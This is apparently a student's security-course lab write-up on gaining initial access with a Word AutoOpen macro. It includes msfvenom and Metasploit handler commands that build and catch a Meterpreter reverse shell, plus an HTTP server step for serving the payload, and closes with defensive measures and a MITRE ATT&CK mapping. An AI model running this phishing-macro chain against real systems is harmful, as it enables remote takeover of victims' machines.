## [😱Main DOC 😱](https://github.com/sophialevasseur/SEC-335/wiki/Week-5-%E2%80%90-Initial-Access-and-Execution)

<img width="475" height="92" alt="image" src="https://github.com/user-attachments/assets/01ecbfa8-3d53-4ddf-86ff-8d3facfcb93c" />



# 🌲Steps🌲 

### 1. Open Word and navigate to View > Macros > View Macros
<img width="371" height="158" alt="image" src="https://github.com/user-attachments/assets/7aacf9f5-2e7b-468c-866d-4db679a796e3" />

### 2. Enter "AutoOpen" as the Macro Name and click Create
<img width="352" height="190" alt="image" src="https://github.com/user-attachments/assets/dfdb5954-1f82-46b6-bbd1-d9e132a7ba19" />

### 3. In the VBA editor, delete the default content and paste the provided macro code
   * [Provided Macro Code](https://github.com/sophialevasseur/SEC-335/blob/main/Week%205/provided_macro_code.txt)
### 4. Replace the placeholder IP address (YOUR_ACTUAL_IP) with the IP address of your attack VM
<img width="530" height="297" alt="image" src="https://github.com/user-attachments/assets/d74feaac-5466-49f6-8d37-56ddabb9a0bc" />


### 5. Set up your Metasploit listener to receive the connection
   * `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=6666 -f exe > RAT.exe`
   * `cd ~/Desktop`
   * `python3 -m http.server 8000`
<img width="609" height="310" alt="image" src="https://github.com/user-attachments/assets/b5a778a6-3efa-4641-94e9-1c4a1268a315" />

### 6. Click the Play button in the VBA editor to execute the macro
<img width="534" height="218" alt="image" src="https://github.com/user-attachments/assets/bd913ab7-ceb2-4d0c-b4bd-a32533cb6405" />


### 7. Verify that a shell session is established in Metasploit
   * `msfconsole -q`
   * `use exploit/multi/handler`
   * `set payload windows/x64/meterpreter/reverse_tcp`
   * `set LHOST 10.0.17.49`
   * `set LPORT 6666`
   * `exploit -j`

<img width="683" height="504" alt="image" src="https://github.com/user-attachments/assets/b872a044-bc49-46da-abd9-ebd81b4186b3" />


### 8. Kill the Metasploit session and restart the listener for subsequent tasks
  * `sessions -k 1`
<img width="424" height="111" alt="image" src="https://github.com/user-attachments/assets/f03b848b-28ba-42c3-877c-5f9c5b4fffc4" />


### 9. Launcher.exe in the documents folder on windows:
<img width="510" height="225" alt="image" src="https://github.com/user-attachments/assets/0616c32a-888f-4fb0-a75d-19ce977e0a0f" />

# Submission💯 
<img width="473" height="185" alt="image" src="https://github.com/user-attachments/assets/eabdc6df-e60b-4ab2-a827-b14b855b0653" />

   1. A video showing the VBA editor with your macro code being pasted
   2. A video of the macro executing and the download occurring
   3. A video of the Meterpreter session being established in Metasploit
   4. An explanation of how this macro achieves code execution, and the MITRE ATT&CK technique ID. 

### ❓Questions❓ 
1. Why is the "AutoOpen" macro name significant? 
   * The AutoOpen macro name is significant because it automatically runs after you open a document. 
2. What defensive measures can organizations implement to block macro-based attacks?
   * Deactivating default macros that are not needed
   * Make sure that users can't re-enable macros that were manually turned off
   * Macro privileges
   * Ensure macros can't contain sensitive information
3. MTIRE ATT&CK technique ID: 

| Step | Technique | MTIRE ATT&CK ID |
| - | - | - |
| Macro Execution | Spearphishing | T1566.001 |
| Payload Download | Ingress Tool Transfer | T1105 |
| Execution via Office Macro | User execution: malicious files | T1204.002 |
| WScript.Shell Execution | command and scripting interpreter | T1059 |
| Writing to Documents Folder | Hide artifacts | T1564 |

# Resources: 
* [Word Macros: The Risk](https://makeofficework.com/word_macros_the_risk.htm)
* [How to protect your organization from malicious macros - ITSAP.00.200](https://www.cyber.gc.ca/en/guidance/how-protect-your-organization-malicious-macros-itsap00200)



